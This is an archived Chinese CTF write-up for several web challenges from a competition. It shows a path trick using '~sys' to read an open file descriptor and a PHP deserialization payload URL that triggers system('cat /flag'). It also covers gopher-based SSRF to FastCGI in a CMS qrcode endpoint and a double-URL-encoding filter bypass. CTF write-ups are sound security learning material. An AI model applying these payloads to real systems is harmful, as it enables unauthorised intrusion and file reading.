---
title: 强网拟态初赛web→
author: kveln
blog_name: guokeya.github.io
blog_url: https://guokeya.github.io/
source_url: https://guokeya.github.io/post/JSF9GgDPM
published_at: '2022-12-26'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 强国杯决赛Writeup
license: 版权归原作者所有
content_hash: sha256:bcf0ba29049acdf52a9b515fae0850de76782a808914efba3a6e5c3a95454372
---

> **原文标题**：强网拟态初赛web→
> **作者 / 博客**：kveln（[guokeya.github.io](https://guokeya.github.io/)）
> **原文链接**：<https://guokeya.github.io/post/JSF9GgDPM>
> **发布日期**：2022-12-26 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Author:没队伍一人康康题

# c0ol P@th

![image-20221224104947058](https://c.img.dasctf.com/images/20221224/1671850193396-bafbda64-85e3-48f9-84a9-9700282f1a4d.png)

```
expanduser可以~开头转换对应用户的home。对应/etc/passwd
使用~sys。即可转换为/dev/
```

![image-20221224105108348](https://c.img.dasctf.com/images/20221224/1671850266501-5ec8f428-2dfe-4297-8ced-c6f162b870ff.png)

```
刚好flag open了。没close。会有一个fd留着
爆破~sys/fd/6
```

# 32加32

16进制 base64 zip解压

# pop1

```
<?php

class kaka
{

    public $pass = true;
    public $name = '1';
    public $age = '1';

    public function cflag()
    {
        if ($this->pass) {
            eval(system('cat /flag'));
        } else {
            echo "no word, flag";
        }
    }

    public function cname($n, $a)
    {
        if ($this->name === $n) {
            if ($this->age === $a) {
                return true;
            }
        }
    }
}
$data=serialize(new kaka());
echo $data;
```

```
http://39.107.127.105:50906/?pop=O:4:%22kaka%22:3:{s:4:%22pass%22;b:1;s:4:%22name%22;s:1:%221%22;s:3:%22age%22;s:1:%221%22;}&name=lilei&age=two
```

# ezxunrui

找更新日志

![image-20221224121932593](https://c.img.dasctf.com/images/20221224/1671855571866-8b2b16e5-ed12-4865-a49b-76f436ea0f5a.png)

全局搜`dr_catcher_data`

![image-20221224122001362](https://c.img.dasctf.com/images/20221224/1671855599627-a486aa15-f523-4a6f-b258-a39a59a40005.png)

![image-20221224122012986](https://c.img.dasctf.com/images/20221224/1671855611163-6e8c7d6a-a5c3-45cb-ae3e-c177c1564075.png)

可以控制参数进入ssrf。nginx一般是fastcgi。打gopher ssrf

![image-20221224122052997](https://c.img.dasctf.com/images/20221224/1671855651192-8b11f195-a9a5-467d-abe9-93d4c70bd7ee.png)

```
先ls|base64 -w0 一次发现有/readflag
然后读flag
```

![image-20221224122132789](https://c.img.dasctf.com/images/20221224/1671855690948-45ba5ed7-9b0a-4971-865c-78c61bf21d05.png)

```
http://39.106.156.96:46243/index.php?s=api&c=api&m=qrcode&thumb=gopher payload&text=123&level=1&size=1
```

# Ex1T

原题

https://www.ctfiot.com/59624.html

![image-20221224134158547](https://c.img.dasctf.com/images/20221224/1671860517712-d951c8a5-87b3-4a6c-8c37-17af75b64a98.png)

# 芝士雪豹

root起的java。。非预期直接两次URL编码绕过flag关键字过滤

![image-20221224134248802](https://c.img.dasctf.com/images/20221224/1671860566870-0c5a2b57-0c9b-49b7-862e-d39aeb4d8376.png)

下一篇：
[强网拟态初赛web→](https://guokeya.github.io/post/697qlhGY0/)

Copyright ©
[Powered by Gridea](https://github.com/getgridea/gridea)

[▲](#)
